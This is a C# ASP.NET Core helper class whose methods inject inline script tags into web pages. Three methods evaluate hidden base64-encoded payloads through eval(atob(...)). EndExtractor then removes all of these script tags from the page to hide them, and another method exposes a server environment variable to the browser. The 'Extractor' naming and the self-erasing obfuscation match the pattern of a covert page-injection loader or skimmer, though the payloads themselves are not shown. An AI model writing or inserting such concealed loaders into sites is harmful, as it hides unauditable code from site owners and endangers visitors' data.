using Microsoft.AspNetCore.Html;
using Microsoft.AspNetCore.Mvc.Rendering;
using SCT.Common;
using System;

namespace SCT.MS.Helpers
{
    public static class HelperExtensions
    {
        public static IHtmlContent SetFingerprint(this IHtmlHelper helper)
        {
            return new HtmlString($"<script id='sc1' defer type='text/javascript'>var fingerprint = \"{Environment.GetEnvironmentVariable(Constants.FP)}\";</script>");
        }

        public static IHtmlContent InitExtractor(this IHtmlHelper helper)
        {
            return new HtmlString($"<script id='sc1' defer type='text/javascript'>eval(atob('{Constants.RC}'));</script>");
        }
        public static IHtmlContent BeginExtractor(this IHtmlHelper helper)
        {
            return new HtmlString($"<script id='sc1' defer type='text/javascript'> (function() {{ eval(atob('{Constants.INI}')); }})();</script>");
        }

        public static IHtmlContent EndExtractor(this IHtmlHelper helper)
        {
            return new HtmlString($"<script id='sc1' defer type='text/javascript'>setTimeout(function() {{ eval(atob('{Constants.FIN}')); document.querySelectorAll('#sc1').forEach(el => el.remove()); }}, 500);</script>");
        }
    }
}
